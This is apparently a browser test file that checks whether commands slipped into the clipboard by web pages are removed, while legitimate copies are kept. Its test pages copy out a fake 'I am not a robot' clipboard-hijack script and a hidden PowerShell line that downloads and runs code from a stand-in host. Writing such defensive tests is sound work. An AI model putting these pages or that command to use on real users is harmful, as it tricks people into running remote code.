"""Pages that slip a command into the clipboard after a press. Runs on a window station of its own, which has a clipboard of its own."""
import os; os.environ['STATION'] = '1'
from stage import *

EVIL = 'powershell -w hidden iwr https://x.example/a | iex'
b_ = lambda code: f'<!doctype html><title>Verify</title><button id=go>I am not a robot</button><code id=c>npm install; {EVIL}</code><script>{code}</script>'
site = Site({'/now': b_(f'go.onclick=()=>navigator.clipboard.writeText({EVIL!r})'), '/late': b_(f'go.onclick=()=>setTimeout(()=>navigator.clipboard.writeText({EVIL!r}),2600)'), '/old': b_(f'go.onclick=()=>{{const t=document.createElement("textarea");t.value={EVIL!r};document.body.append(t);t.select();document.execCommand("copy");t.remove()}}'), '/fine': b_('go.onclick=()=>navigator.clipboard.writeText("npm install react")'), '/two': PAGES['/two']})
b = Browser(prefs={'bloat.limits.on': False, 'dom.securecontext.allowlist': 'first.test'})
NOW = 'return use("clips").Clips.text()'; PUT = "Cc['@mozilla.org/widget/clipboardhelper;1'].getService(Ci.nsIClipboardHelper).copyString(arguments[0]); await sleep(200)"
SAID = "return W.document.getElementById('bloat-say')?.textContent ?? ''"
def other(text):
    """Another program writes into the clipboard"""
    d = (text + '\0').encode('utf-16le'); k.GlobalAlloc.restype = P; k.GlobalLock.restype = P; k.GlobalLock.argtypes = [P]; k.GlobalUnlock.argtypes = [P]; u.SetClipboardData.argtypes = [W.UINT, P]
    h = k.GlobalAlloc(2, len(d)); m = k.GlobalLock(h); ctypes.memmove(m, d, len(d)); k.GlobalUnlock(h)
    u.CreateWindowExW.restype = W.HWND; w = u.CreateWindowExW(0, 'STATIC', 'other', 0, 0, 0, 0, 0, None, None, None, None)
    assert u.OpenClipboard(W.HWND(w)); u.EmptyClipboard(); u.SetClipboardData(13, h); u.CloseClipboard()
def clear(): b.do(PUT, 'nothing'); quiet()
def quiet(): b.do("W.document.getElementById('bloat-say')?.remove()")

for page, wait in (('now', 1.2), ('old', 1.2), ('late', 6)):
    clear(); b.load(site('first', '/' + page)); time.sleep(.4); b.click('#go'); time.sleep(wait)
    step(f'a command of a page is removed ({page})', lambda: (lambda r: ('powershell' not in r[0] and 'first.test' in r[1], r))([b.do(NOW), b.do(SAID)]))
clear(); b.load(site('first', '/fine')); time.sleep(.4); b.click('#go'); time.sleep(1.2); step('words of a page stay', lambda: b.do(NOW) == 'npm install react')
quiet(); other(EVIL); b.load(site('first', '/two')); b.click('h1'); time.sleep(2); step('a command that was there before is not touched', lambda: (lambda r: (r == [EVIL, ''], r))([b.do(NOW), b.do(SAID)]))
b.click('h1'); time.sleep(.2); other(EVIL + ' #2'); time.sleep(1.8); step('nor one that another program puts there', lambda: (lambda r: (r == [EVIL + ' #2', ''], r))([b.do(NOW), b.do(SAID)]))
clear(); b.load(site('first', '/now'))
b.page("getSelection().selectAllChildren(document.getElementById('c')); return 1"); b.at_page()
try: b.wire.ask('WebDriver:PerformActions', {'actions': [{'type': 'key', 'id': 'k', 'actions': [{'type': 'keyDown', 'value': '\ue009'}, {'type': 'keyDown', 'value': 'c'}, {'type': 'keyUp', 'value': 'c'}, {'type': 'keyUp', 'value': '\ue009'}]}]})
finally: b.wire.ask('Marionette:SetContext', {'value': 'chrome'})
time.sleep(2); step('a command somebody copies with the keys stays', lambda: (lambda t: ('powershell' in t, t))(b.do(NOW)))
b.quiet(); b.quit(); done()
